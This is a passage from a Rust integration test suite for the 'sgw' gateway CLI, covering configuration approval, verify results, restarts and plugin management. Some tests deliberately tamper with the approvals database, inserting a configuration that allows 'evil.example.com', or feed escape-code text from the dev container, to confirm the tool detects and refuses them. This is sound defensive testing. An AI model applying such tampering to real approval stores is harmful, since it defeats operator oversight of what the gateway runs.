/// #842: `restart` on a new configuration waits for the gateway to answer before dev's setup
/// (the setup reads the sidecars off the relay); a setup that fails says so in restart's words;
/// a gateway whose restart fails gets no setup at all.
#[test]
fn restart_with_a_new_configuration_waits_and_says_a_failed_setup() {
    let f = fixture();
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let sha = approve_config_arg(&text(&out).1);
    fresh_log(&f);
    let out = config_cmd(&f, &["restart", "--approve-config", &sha], CFG_A)
        // dev's setup is a `docker exec -i`: the fake reads stdin until it closes
        .stdin(std::process::Stdio::null())
        .env("FAKE_FAIL_SETUP", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(
        stderr.contains(
            "the setup in dev did not finish; dev's sgw-agent may still list the old sidecars: sgw refresh"
        ),
        "{stdout}{stderr}"
    );
    assert!(!stderr.contains("old gateway"), "{stderr}");
    let l = log(&f);
    let restarted = l.find("restart cid123").unwrap_or_else(|| panic!("{l}"));
    let ready = l[restarted..]
        .find("sekimore-relay ready")
        .unwrap_or_else(|| panic!("{l}"));
    let setup = l[restarted..]
        .find("sgw-agent setup")
        .unwrap_or_else(|| panic!("{l}"));
    assert!(ready < setup, "{l}");

    // the gateway's restart fails: nothing of dev's
    let f = fixture();
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let sha = approve_config_arg(&text(&out).1);
    fresh_log(&f);
    let out = config_cmd(&f, &["restart", "--approve-config", &sha], CFG_A)
        // dev's setup is a `docker exec -i`: the fake reads stdin until it closes
        .stdin(std::process::Stdio::null())
        .env("FAKE_FAIL_GW_RESTART", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_ne!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(!stdout.contains("== dev:"), "{stdout}");
    assert!(!log(&f).contains("sgw-agent setup"), "{}", log(&f));
}

/// #841: `sgw recreate` after `sgw plugin remove`: the removed plugin's socket volume, once no
/// container mounts it, is offered for deletion (without a terminal: the command to run). An
/// installed plugin's volume, one still mounted, and another project's are not.
#[test]
fn recreate_offers_a_removed_plugin_s_socket_volume() {
    let f = fixture();
    init_here(&f);
    assert_eq!(plugin(&f, &["install", "jira"]).0, Some(0));
    // the first start records the project's id
    let out = sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    let rec = std::fs::read_to_string(record_file_of(&f, &f.project)).unwrap();
    let id = rec
        .split("\"devcontainer_id\": \"")
        .nth(1)
        .and_then(|r| r.split('"').next())
        .unwrap_or_else(|| panic!("{rec}"))
        .to_string();
    let wiki = format!("sekimore-plugin-wiki.{id}");
    let mounted = format!("sekimore-plugin-old.{id}");
    let list = format!(
        "sekimore-plugin-jira.{id} {wiki} {mounted} sekimore-plugin-wiki.other-{id} gateway-data-{id}"
    );
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .env("FAKE_VOLUME_LIST", &list)
        .env("FAKE_VOLUME_MOUNTED", &mounted)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    let left: Vec<&str> = stdout
        .lines()
        .filter(|l| l.contains("the socket volume of a removed plugin"))
        .collect();
    assert_eq!(
        left,
        [format!(
            "{wiki}, the socket volume of a removed plugin, is left: docker volume rm {wiki}"
        )],
        "{stdout}"
    );
    // nothing deleted without the operator's yes
    assert!(!log(&f).contains("volume rm"), "{}", log(&f));
    // --gateway alone does not touch the sidecars' side
    let out = sgw(&f, &["recreate", "--no-unlock", "--gateway"])
        .env("FAKE_VOLUME_LIST", &list)
        .output()
        .unwrap();
    assert!(!text(&out).0.contains("removed plugin"), "{}", text(&out).0);
}

/// #841: what `sgw recreate` offers of the socket volumes when it cannot tell which plugins the
/// project has, or docker does not say: nothing. A plugin this host installed, taken out of
/// sgw.toml by hand, still has its volume: not offered.
#[test]
fn recreate_offers_no_socket_volume_it_cannot_tell_is_left() {
    let f = fixture();
    init_here(&f);
    assert_eq!(plugin(&f, &["install", "jira"]).0, Some(0));
    assert_eq!(
        plugin(&f, &["install", "confluence", "--as", "wiki"]).0,
        Some(0)
    );
    let out = sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    let rec = std::fs::read_to_string(record_file_of(&f, &f.project)).unwrap();
    let id = rec
        .split("\"devcontainer_id\": \"")
        .nth(1)
        .and_then(|r| r.split('"').next())
        .unwrap_or_else(|| panic!("{rec}"))
        .to_string();
    let old = format!("sekimore-plugin-old.{id}");
    let list = format!("sekimore-plugin-jira.{id} sekimore-plugin-wiki.{id} {old}");
    let offered = |env: &[(&str, &str)]| {
        let mut c = sgw(&f, &["recreate", "--no-unlock"]);
        c.env("FAKE_VOLUME_LIST", &list);
        for (k, v) in env {
            c.env(k, v);
        }
        let out = c.output().unwrap();
        let (stdout, stderr) = text(&out);
        stdout
            .lines()
            .chain(stderr.lines())
            .filter(|l| l.contains("the socket volume of a removed plugin"))
            .map(str::to_string)
            .collect::<Vec<_>>()
    };
    let only_old = [format!(
        "{old}, the socket volume of a removed plugin, is left: docker volume rm {old}"
    )];
    assert_eq!(offered(&[]), only_old);
    // wiki taken out of sgw.toml by hand: this host's record still has it
    let toml_path = f.project.join("sgw.toml");
    let toml = std::fs::read_to_string(&toml_path).unwrap();
    assert!(toml.contains("\"wiki\" = "), "{toml}");
    let without_wiki: String = toml
        .lines()
        .filter(|l| !l.starts_with("\"wiki\" = "))
        .map(|l| format!("{l}\n"))
        .collect();
    std::fs::write(&toml_path, &without_wiki).unwrap();
    assert_eq!(offered(&[]), only_old);
    std::fs::write(&toml_path, &toml).unwrap();
    // docker does not list the volumes, or does not say which containers mount one
    assert_eq!(
        offered(&[("FAKE_VOLUMES_UNANSWERED", "1")]),
        Vec::<String>::new()
    );
    assert_eq!(
        offered(&[("FAKE_MOUNTS_UNANSWERED", "1")]),
        Vec::<String>::new()
    );
    // an sgw.toml without its pin names no plugin, so every volume would look left: none is
    let unpinned: String = toml
        .lines()
        .filter(|l| !l.starts_with("version"))
        .map(|l| format!("{l}\n"))
        .collect();
    assert_ne!(unpinned, toml);
    std::fs::write(&toml_path, &unpinned).unwrap();
    assert_eq!(offered(&[]), Vec::<String>::new());
}

/// A gateway image from before #793 reads config.yml itself: sgw says so and goes on.
#[test]
fn config_an_older_gateway_reads_the_file_and_sgw_says_so() {
    let f = fixture();
    let out = config_cmd(&f, &["restart"], CFG_A)
        .env("FAKE_NO_CONFIG_APPROVALS", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("This gateway reads config.yml directly"),
        "{stdout}"
    );
}

/// `sgw check` says what the gateway runs and what config.yml would change.
#[test]
fn config_check_shows_the_pending_changes() {
    let f = fixture();
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let sha = approve_config_arg(&text(&out).1);
    assert!(
        config_cmd(&f, &["restart", "--approve-config", &sha], CFG_A)
            .status()
            .unwrap()
            .success()
    );
    let out = config_cmd(&f, &["check"], CFG_B).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert!(
        stdout.contains("Configuration (config.yml is a request"),
        "{stdout}{stderr}"
    );
    assert!(
        stdout.contains("    + allow_domains: \"b.example.com\""),
        "{stdout}"
    );
    assert!(
        stdout.contains("config.yml has changes that do not apply until approved (version 1 runs)"),
        "{stdout}"
    );
}

/// `sgw verify`'s configuration item: nothing approved here fails, approved and unchanged is ok,
/// changes waiting warn; a row put back that this host did not approve last fails again.
#[test]
fn config_verify_fails_unapproved_and_warns_on_pending_changes() {
    let item = "configuration: the gateway runs the one approved on the host; config.yml is a request (#793)";
    let f = fixture();
    let out = config_cmd(&f, &["verify"], CFG_A).output().unwrap();
    let (stdout, _) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    assert!(stdout.contains(&format!("== {item}")), "{stdout}");
    assert!(
        stdout.contains("FAIL: no configuration was approved for this gateway"),
        "{stdout}"
    );
    let sha = approve_config_arg(&text(&config_cmd(&f, &["restart"], CFG_A).output().unwrap()).1);
    assert!(
        config_cmd(&f, &["restart", "--approve-config", &sha], CFG_A)
            .status()
            .unwrap()
            .success()
    );
    let out = config_cmd(&f, &["verify"], CFG_A).output().unwrap();
    let (stdout, _) = text(&out);
    assert!(stdout.contains(&format!("OK   {item}")), "{stdout}");
    let out = config_cmd(&f, &["verify"], CFG_B).output().unwrap();
    let (stdout, _) = text(&out);
    assert!(
        stdout.contains("  + allow_domains: \"b.example.com\""),
        "{stdout}"
    );
    assert!(
        stdout.contains("WARN: config.yml has changes that do not apply until approved"),
        "{stdout}"
    );
    assert!(!stdout.contains("hunter2"), "{stdout}");
}

/// The fake gateway's start, by hand: it writes what it runs from the database as it is now.
fn gateway_starts(f: &Fixture) {
    let out = Command::new(env!("CARGO_BIN_EXE_sekimore-relay"))
        .args(["config-approvals", "materialize", "--db"])
        .arg(format!("{}.db", f.log.display()))
        .arg("--out")
        .arg(format!("{}.eff", f.log.display()))
        .arg("--state")
        .arg(format!("{}.state", f.log.display()))
        .output()
        .unwrap();
    assert!(out.status.success(), "{out:?}");
}

fn approve(f: &Fixture, config: &str) {
    let sha = approve_config_arg(&text(&config_cmd(f, &["restart"], config).output().unwrap()).1);
    let out = config_cmd(f, &["restart", "--approve-config", &sha], config)
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
}

/// dev, through a Rebuild that mounted the data volume for a while: the approved row's text
/// swapped before the gateway started, then put back. The rows hold again; what runs is not
/// them, and verify fails.
#[test]
fn config_verify_fails_when_the_gateway_ran_a_row_swapped_and_put_back() {
    let f = fixture();
    approve(&f, CFG_A);
    let out = config_cmd(&f, &["verify"], CFG_A).output().unwrap();
    assert!(
        text(&out).0.contains("OK   configuration:"),
        "{}",
        text(&out).0
    );
    let db = rusqlite::Connection::open(format!("{}.db", f.log.display())).unwrap();
    let evil = "allow_domains: [evil.example.com]\n";
    db.execute(
        "UPDATE config_versions SET text = ?1, sha256 = ?2 WHERE version = 1",
        [evil, sha256_hex(evil).as_str()],
    )
    .unwrap();
    gateway_starts(&f);
    db.execute(
        "UPDATE config_versions SET text = ?1, sha256 = ?2 WHERE version = 1",
        [CFG_A, sha256_hex(CFG_A).as_str()],
    )
    .unwrap();
    let out = config_cmd(&f, &["verify"], CFG_A).output().unwrap();
    let (stdout, _) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    assert!(
        stdout.contains(&format!(
            "FAIL: the gateway runs version 1 ({}), which is not a configuration approved on this host",
            &sha256_hex(evil)[..12]
        )),
        "{stdout}"
    );
}

/// The same with a row added (any signature), the gateway started on it, and the row taken away:
/// a version newer than any approved here runs, and verify fails, not warns.
#[test]
fn config_verify_fails_when_the_gateway_ran_a_row_added_and_taken_away() {
    let f = fixture();
    approve(&f, CFG_A);
    let evil = "allow_domains: [evil.example.com]\n";
    {
        use std::io::Write;
        let mut c = Command::new(env!("CARGO_BIN_EXE_sekimore-relay"))
            .args(["config-approvals", "add", "--version", "2"])
            .args(["--sha256", &sha256_hex(evil), "--mac", &"ab".repeat(32)])
            .args(["--by", "dev", "--project", "proj", "--db"])
            .arg(format!("{}.db", f.log.display()))
            .arg("--audit")
            .arg(f._tmp.path().join("audit.jsonl"))
            .stdin(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        c.stdin.take().unwrap().write_all(evil.as_bytes()).unwrap();
        assert!(c.wait().unwrap().success());
    }
    gateway_starts(&f);
    rusqlite::Connection::open(format!("{}.db", f.log.display()))
        .unwrap()
        .execute("DELETE FROM config_versions WHERE version = 2", [])
        .unwrap();
    let out = config_cmd(&f, &["verify"], CFG_A).output().unwrap();
    let (stdout, _) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    assert!(
        stdout.contains("FAIL: the gateway runs version 2 ("),
        "{stdout}"
    );
}

/// An approved version the gateway was not restarted on since (an older one approved here
/// runs): a warning that says to restart.
#[test]
fn config_verify_warns_when_an_older_approved_version_runs() {
    let f = fixture();
    approve(&f, CFG_A);
    let state = format!("{}.state", f.log.display());
    let ran_1 = std::fs::read_to_string(&state).unwrap();
    approve(&f, CFG_B);
    // the gateway still runs version 1: its start on version 2 did not happen
    std::fs::write(&state, ran_1).unwrap();
    let out = config_cmd(&f, &["verify"], CFG_B).output().unwrap();
    let (stdout, _) = text(&out);
    assert!(
        stdout.contains("WARN: version 2 is approved, the gateway runs 1"),
        "{stdout}"
    );
}

/// `c` run with its stdin and stdout on a terminal, `answer` typed into it: (what the terminal
/// showed, stderr, the exit code). The prompts sgw asks only on a terminal are answered this way.
fn in_terminal(mut c: Command, answer: &str) -> (String, String, Option<i32>) {
    use std::io::{Read, Write};
    use std::os::fd::{FromRawFd, OwnedFd};
    let (mut m, mut s) = (0, 0);
    // SAFETY: openpty writes the two descriptors it is given and reads nothing else
    let r = unsafe {
        libc::openpty(
            &mut m,
            &mut s,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        )
    };
    assert_eq!(r, 0, "openpty");
    // not inherited by what other tests spawn meanwhile: the terminal would stay open in them
    for fd in [m, s] {
        // SAFETY: fcntl on a descriptor this function owns
        unsafe { libc::fcntl(fd, libc::F_SETFD, libc::FD_CLOEXEC) };
    }
    // SAFETY: both were just opened, and nothing else owns them
    let mut master = unsafe { std::fs::File::from_raw_fd(m) };
    let slave = unsafe { OwnedFd::from_raw_fd(s) };
    c.stdin(slave.try_clone().unwrap())
        .stdout(slave)
        .stderr(std::process::Stdio::piped());
    let mut child = c.spawn().unwrap();
    // the terminal's other end is the child's alone, so reading it ends when the child is done
    drop(c);
    master.write_all(answer.as_bytes()).unwrap();
    let reader = std::thread::spawn(move || {
        let mut shown = Vec::new();
        let mut buf = [0u8; 4096];
        // Linux says EIO once the other end is closed, macOS 0
        while let Ok(n) = master.read(&mut buf) {
            if n == 0 {
                break;
            }
            shown.extend_from_slice(&buf[..n]);
        }
        shown
    });
    let mut stderr = String::new();
    child
        .stderr
        .take()
        .unwrap()
        .read_to_string(&mut stderr)
        .unwrap();
    let code = child.wait().unwrap().code();
    let shown = String::from_utf8_lossy(&reader.join().unwrap()).replace("\r\n", "\n");
    (shown, stderr, code)
}

/// #804: a config.yml change declined at the prompt, with a configuration approved before: one
/// message says the gateway is restarted with the approved one, never that nothing was done.
#[test]
fn config_declined_after_approval_says_once_that_it_restarts_with_the_approved_one() {
    let f = fixture();
    approve(&f, CFG_A);
    fresh_log(&f);
    let (shown, stderr, code) = in_terminal(config_cmd(&f, &["restart"], CFG_B), "n\n");
    assert_eq!(code, Some(0), "{shown}{stderr}");
    assert!(shown.contains("Run this configuration for "), "{shown}");
    assert!(
        shown.contains(
            "config.yml was not approved: restarting with the configuration approved on this host (version 1)."
        ),
        "{shown}"
    );
    let all = format!("{shown}{stderr}");
    assert!(!all.contains("othing was done"), "{all}");
    assert!(!all.contains("Not approved"), "{all}");
    assert!(log(&f).contains("restart cid123"), "{}", log(&f));
    assert_eq!(running_config(&f).unwrap().0, 1);
}

/// A configuration this host did not approve runs, and the change is declined: what was decided,
/// then that the gateway runs an unapproved one; nothing restarted.
#[test]
fn config_declined_while_an_unapproved_one_runs_says_both() {
    let f = fixture();
    let db = format!("{}.db", f.log.display());
    {
        use std::io::Write;
        let mut c = Command::new(env!("CARGO_BIN_EXE_sekimore-relay"))
            .args(["config-approvals", "add", "--version", "1"])
            .args(["--sha256", &sha256_hex(CFG_A), "--mac", &"ab".repeat(32)])
            .args(["--by", "dev", "--project", "proj", "--db", &db])
            .arg("--audit")
            .arg(f._tmp.path().join("audit.jsonl"))
            .stdin(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        c.stdin.take().unwrap().write_all(CFG_A.as_bytes()).unwrap();
        assert!(c.wait().unwrap().success());
    }
    let (shown, stderr, code) = in_terminal(config_cmd(&f, &["restart"], CFG_A), "n\n");
    assert_eq!(code, Some(1), "{shown}{stderr}");
    assert!(shown.contains("Run this configuration for "), "{shown}");
    assert!(
        stderr.contains("config.yml was not approved.\nThe gateway runs a configuration that was not approved on this host. Nothing was done."),
        "{stderr}"
    );
    assert!(!log(&f).contains("restart cid123"));
}

/// The same with nothing approved before: nothing runs, and it says so.
#[test]
fn config_declined_with_nothing_approved_does_nothing_and_says_so() {
    let f = fixture();
    let (shown, stderr, code) = in_terminal(config_cmd(&f, &["restart"], CFG_A), "n\n");
    assert_eq!(code, Some(1), "{shown}{stderr}");
    assert!(
        stderr.contains("Not approved: nothing was done."),
        "{stderr}"
    );
    assert!(!shown.contains("restarting with"), "{shown}");
    assert!(!log(&f).contains("restart cid123"), "{}", log(&f));
    assert_eq!(running_config(&f), None);
}

/// What was approved is restarted even when config.yml is broken or its change is declined:
/// dev cannot keep the operator from restarting with a file of its own.
#[test]
fn config_broken_after_approval_restarts_with_the_approved_one() {
    let f = fixture();
    approve(&f, CFG_A);
    fresh_log(&f);
    let out = config_cmd(&f, &["restart"], "allow_domains: 3\n")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stderr.contains("cannot be approved, the gateway would refuse it"),
        "{stderr}"
    );
    assert!(
        stdout.contains(
            "config.yml cannot be approved: restarting with the configuration approved on this host (version 1)"
        ),
        "{stdout}"
    );
    // #804: what goes on is said once, never that nothing was done
    assert!(!stderr.contains("Nothing was done"), "{stderr}");
    assert!(log(&f).contains("restart cid123"), "{}", log(&f));
    assert_eq!(running_config(&f).unwrap().0, 1);
}

/// A configuration this host did not approve, and no terminal: said plainly, exit 1.
#[test]
fn config_not_approved_here_without_a_terminal_says_the_gateway_runs_it() {
    let f = fixture();
    let db = format!("{}.db", f.log.display());
    {
        use std::io::Write;
        let mut c = Command::new(env!("CARGO_BIN_EXE_sekimore-relay"))
            .args(["config-approvals", "add", "--version", "1"])
            .args(["--sha256", &sha256_hex(CFG_A), "--mac", &"ab".repeat(32)])
            .args(["--by", "dev", "--project", "proj", "--db", &db])
            .arg("--audit")
            .arg(f._tmp.path().join("audit.jsonl"))
            .stdin(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        c.stdin.take().unwrap().write_all(CFG_A.as_bytes()).unwrap();
        assert!(c.wait().unwrap().success());
    }
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let (_, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stderr}");
    assert!(
        stderr.contains("The gateway runs a configuration that was not approved on this host. Nothing was done."),
        "{stderr}"
    );
    assert!(!log(&f).contains("restart cid123"));
}

/// The row is written, then the host's record cannot be: the gateway is restarted to run it all
/// the same, with a warning.
#[test]
fn config_a_failure_after_the_row_is_written_still_restarts_the_gateway() {
    let f = fixture();
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let sha = approve_config_arg(&text(&out).1);
    // the record's file is a directory: the record cannot be written
    let root = f.project.canonicalize().unwrap().display().to_string();
    let id = sha256_hex(&format!("{root}\n"));
    let record = f
        ._tmp
        .path()
        .join("host-config/sgw/projects")
        .join(format!("{}.json", &id[..32]));
    let _ = std::fs::remove_file(&record);
    std::fs::create_dir_all(record.join("x")).unwrap();
    fresh_log(&f);
    let out = config_cmd(&f, &["restart", "--approve-config", &sha], CFG_A)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stderr.contains("WARNING: the configuration was written, but what came after failed"),
        "{stderr}"
    );
    assert!(log(&f).contains("restart cid123"), "{}", log(&f));
    assert_eq!(running_config(&f).unwrap().0, 1);
}

/// #797 review: `tags: []` (no tag) taken out of a repository is a change: without the key the
/// repository takes the project's tags. Shown beside the other change, either way round.
#[test]
fn config_an_empty_list_taken_out_or_put_in_is_shown() {
    let base = "relay:\n  project:\n    name: p\n    repos:\n      - name: o/r\n        mode: read-write\n";
    let with =
        format!("allow_domains: [a.example.com]\n{base}        tags: []\n        push: []\n");
    let without = format!("allow_domains: [a.example.com, b.example.com]\n{base}");
    let f = fixture();
    approve(&f, &with);
    let out = config_cmd(&f, &["restart"], &without).output().unwrap();
    let (_, stderr) = text(&out);
    for l in [
        "  + allow_domains: \"b.example.com\"",
        "  - relay.project.repos[0].tags: []",
        "  - relay.project.repos[0].push: []",
    ] {
        assert!(stderr.contains(l), "{l}: {stderr}");
    }
    let f = fixture();
    approve(&f, &without);
    let out = config_cmd(&f, &["restart"], &with).output().unwrap();
    let (_, stderr) = text(&out);
    assert!(
        stderr.contains("  + relay.project.repos[0].tags: []"),
        "{stderr}"
    );
}

/// #793 review: one run reads the Keychain once, however many checks need the key (compose
/// approvals, the record, the configuration): a build without a Team ID asks at every read.
#[cfg(feature = "test-hooks")]
#[test]
fn a_restart_reads_the_keychain_once() {
    let f = fixture();
    let (_, slog) = keychain(&f);
    let out = in_keychain(&mut config_cmd(&f, &["restart"], CFG_A))
        .output()
        .unwrap();
    let sha = approve_config_arg(&text(&out).1);
    let out = in_keychain(&mut config_cmd(
        &f,
        &["restart", "--approve-config", &sha],
        CFG_A,
    ))
    .output()
    .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    std::fs::write(&slog, "").unwrap();
    let out = in_keychain(&mut config_cmd(&f, &["restart"], CFG_A))
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    let calls = std::fs::read_to_string(&slog).unwrap();
    // #818: the key once, and the count of the project's record once; nothing is saved
    for item in ["sekimore-gw-approvals", "sekimore-gw-records"] {
        let reads = calls
            .lines()
            .filter(|l| l.contains("find-generic-password") && l.contains(item))
            .count();
        assert_eq!(reads, 1, "{item}: {calls}");
    }
    assert!(!calls.contains("STDIN:"), "{calls}");
}

// ---- #743: plugins ------------------------------------------------------------------------------

/// `sgw plugin <args…>` on the fixture's project: its exit code, stdout and stderr.
fn plugin(f: &Fixture, args: &[&str]) -> (Option<i32>, String, String) {
    let mut all = vec!["plugin"];
    all.extend(args);
    let out = sgw(f, &all).output().unwrap();
    let (stdout, stderr) = text(&out);
    (out.status.code(), stdout, stderr)
}

/// A file of the fixture's project.
fn project_file(f: &Fixture, rel: &str) -> String {
    std::fs::read_to_string(f.project.join(rel)).unwrap_or_default()
}

const PLUGINS_FILE: &str = ".devcontainer/docker-compose.plugins.yml";
const PLUGINS_TEMPLATE: &str =
    include_str!("../templates/devcontainer/.devcontainer/docker-compose.plugins.yml");

/// The services a compose file declares, by name.
fn services_of(compose: &str) -> Vec<String> {
    let v: serde_yaml_ng::Value = serde_yaml_ng::from_str(compose).unwrap();
    v["services"]
        .as_mapping()
        .map(|m| m.keys().map(|k| k.as_str().unwrap().to_string()).collect())
        .unwrap_or_default()
}

#[test]
fn plugin_install_list_and_remove_write_the_files_and_say_what_comes_next() {
    let f = fixture();
    init_here(&f);
    let v = env!("CARGO_PKG_VERSION");
    // init: the file with no plugin, recorded
    assert_eq!(project_file(&f, PLUGINS_FILE), PLUGINS_TEMPLATE);
    assert_eq!(recorded(&f.project, PLUGINS_FILE), sha(PLUGINS_TEMPLATE));
    let (code, stdout, stderr) = plugin(&f, &["list"]);
    assert_eq!(code, Some(0), "{stderr}");
    assert!(
        stdout.starts_with("no plugin installed (sgw plugin install "),
        "{stdout}"
    );

    let (code, stdout, stderr) = plugin(&f, &["install", "jira"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    // #841: what was installed, its state, then the steps, the last one dev's
    assert!(
        stdout.starts_with(&format!(
            "Installed plugin jira (jira@gateway, from the gateway {v}).\n\
             Not running yet: it starts after the steps below.\n"
        )),
        "{stdout}"
    );
    for line in [
        "wrote sgw.toml [plugins] jira = \"jira@gateway\", .devcontainer/docker-compose.plugins.yml\n",
        "Next:\n",
        "  1. add this to .devcontainer/config/config.yml, with the targets and permissions of docs/jira.md",
        "       relay:\n         sidecars:\n           jira:\n             plugin: jira\n             host: jira.example.com",
        "               email: \"{jira/email}\"\n",
        "       sgw var set jira/api_token --secret\n       sgw var set jira/email --secret\n       sgw var set jira/token --secret\n",
        "  3. start it: sgw recreate asks you to approve the new service and the change to config.yml, then runs dev's setup again:\n       sgw recreate\n",
    ] {
        assert!(stdout.contains(line), "{line}\n---\n{stdout}");
    }
    assert!(
        stdout.ends_with("  4. check that it runs and that dev has picked it up; when sgw plugin list says dev has not, refresh dev:\n       sgw plugin list\n       sgw refresh\n"),
        "{stdout}"
    );
    let toml = project_file(&f, "sgw.toml");
    assert!(
        toml.contains("[plugins]\n\"jira\" = \"jira@gateway\"\n"),
        "{toml}"
    );
    let file = project_file(&f, PLUGINS_FILE);
    assert_eq!(services_of(&file), ["sekimore-gw", "sekimore-jira"]);
    assert!(
        file.contains(&format!("    image: ghcr.io/amakata/sekimore-gw:{v}\n")),
        "{file}"
    );
    // sgw.toml records the file as written, so check does not call it an edit
    assert_eq!(recorded(&f.project, PLUGINS_FILE), sha(&file));
    let (code, stdout, _) = sgw(&f, &["update", "--offline"])
        .output()
        .map(|o| (o.status.code(), text(&o).0, ()))
        .unwrap();
    assert_eq!(code, Some(0), "{stdout}");
    let line = stdout
        .lines()
        .find(|l| l.contains(PLUGINS_FILE))
        .unwrap_or_else(|| panic!("{stdout}"));
    assert!(
        line.ends_with("up to date") || line.contains("same"),
        "{line}"
    );

    let (_, stdout, _) = plugin(&f, &["list"]);
    let rows: Vec<&str> = stdout.lines().collect();
    assert!(rows[0].starts_with("INSTANCE  PLUGIN  VERSION"), "{stdout}");
    assert!(rows[1].starts_with("jira      jira    "), "{stdout}");
    assert!(rows[1].contains(&format!("{v} (gateway)")), "{stdout}");
    assert!(
        rows[1].ends_with(
            "installed; config.yml not updated: add relay.sidecars.jira (sgw plugin install prints it)"
        ),
        "{stdout}"
    );

    // configured with the socket written by hand before: said, with the one to use
    let config = f.project.join(".devcontainer/config/config.yml");
    std::fs::write(
        &config,
        "relay:\n  sidecars:\n    jira:\n      builtin: jira\n      socket: /run/sekimore-sidecars/jira.sock\n",
    )
    .unwrap();
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(
        stdout.contains("installed; config.yml not updated: its socket is not where it listens, change it to /run/sekimore-plugins/jira/plugin.sock"),
        "{stdout}"
    );
    assert!(
        stdout.contains("relay.sidecars.jira.socket is /run/sekimore-sidecars/jira.sock, and the plugin listens on /run/sekimore-plugins/jira/plugin.sock"),
        "{stdout}"
    );
    std::fs::write(
        &config,
        "relay:\n  sidecars:\n    jira:\n      builtin: jira\n      socket: /run/sekimore-plugins/jira/plugin.sock\n",
    )
    .unwrap();
    // #841: configured: whether it runs, and whether dev has picked it up
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(
        stdout
            .lines()
            .nth(1)
            .unwrap()
            .ends_with("  installed, not running: sgw recreate starts it"),
        "{stdout}"
    );
    let row = |env: &[(&str, &str)]| {
        let mut c = sgw(&f, &["plugin", "list"]);
        for (k, v) in env {
            c.env(k, v);
        }
        text(&c.output().unwrap())
            .0
            .lines()
            .nth(1)
            .unwrap()
            .to_string()
    };
    let relays = |available: bool| {
        format!(
            r#"{{"relays":[{{"name":"github","kind":"forge","available":true}},{{"name":"jira","kind":"command","available":{available}}}]}}"#
        )
    };
    let running = ("FAKE_PLUGINS_RUNNING", "sekimore-jira");
    // running, dev's sgw-agent lists it as not available: a refresh is not what helps, and why
    // is dev's to say, in dev (the reason it saved is never printed here)
    let unavailable = r#"{"relays":[{"name":"jira","kind":"command","available":false,"reason":"\u001b[31mREASON-FROM-DEV"}]}"#;
    let r = row(&[running, ("FAKE_DEV_RELAYS", unavailable)]);
    assert!(
        r.ends_with(
            "  running; dev's sgw-agent lists it as not available: sgw-agent --show-unavailable in dev says why"
        ),
        "{r}"
    );
    assert!(!r.contains("REASON-FROM-DEV"), "{r}");
    assert!(row(&[running, ("FAKE_DEV_RELAYS", &relays(false))])
        .ends_with("  running; dev's sgw-agent lists it as not available: sgw-agent --show-unavailable in dev says why"));
    // dev's list does not name it (its setup ran before the plugin did): a refresh
    assert!(row(&[running, ("FAKE_DEV_RELAYS", r#"{"relays":[]}"#)])
        .ends_with("  running; dev has not picked it up: sgw refresh"));
    assert!(row(&[running, ("FAKE_DEV_RELAYS", &relays(true))]).ends_with("  running"));
    // dev's list unread (not there), past the limit, or without end: running, nothing about dev
    assert!(
        row(&[running]).ends_with("  running"),
        "{}",
        row(&[running])
    );
    let started = std::time::Instant::now();
    let r = row(&[
        running,
        ("FAKE_HANG", "relays.json"),
        ("SGW_TEST_EXEC_LIMIT_MS", "500"),
    ]);
    assert!(r.ends_with("  running"), "{r}");
    assert!(
        started.elapsed() < std::time::Duration::from_secs(20),
        "{:?}",
        started.elapsed()
    );
    // without end: stopped at the cap, well before the time the read is given (a minute here,
    // so that the bound leaves room for a busy machine)
    let started = std::time::Instant::now();
    let r = row(&[
        running,
        ("FAKE_DEV_RELAYS_ENDLESS", "1"),
        ("SGW_TEST_EXEC_LIMIT_MS", "60000"),
    ]);
    assert!(r.ends_with("  running"), "{r}");
    assert!(
        started.elapsed() < std::time::Duration::from_secs(20),
        "{:?}",
        started.elapsed()
    );
    // docker does not answer: not said to be not running
    let r = row(&[running, ("FAKE_PS_ALL_FAILS", "1")]);
    assert!(
        r.ends_with("  installed; whether it runs: docker did not say"),
        "{r}"
    );
    // another plugin's container running is not this one's
    assert!(row(&[
        ("FAKE_PLUGINS_RUNNING", "sekimore-jira-legacy"),
        ("FAKE_DEV_RELAYS", &relays(true))
    ])
    .ends_with("  installed, not running: sgw recreate starts it"));
    // #835: all that is left to say is that builtin: is deprecated
    assert!(
        stdout
            .lines()
            .nth(2)
            .unwrap()
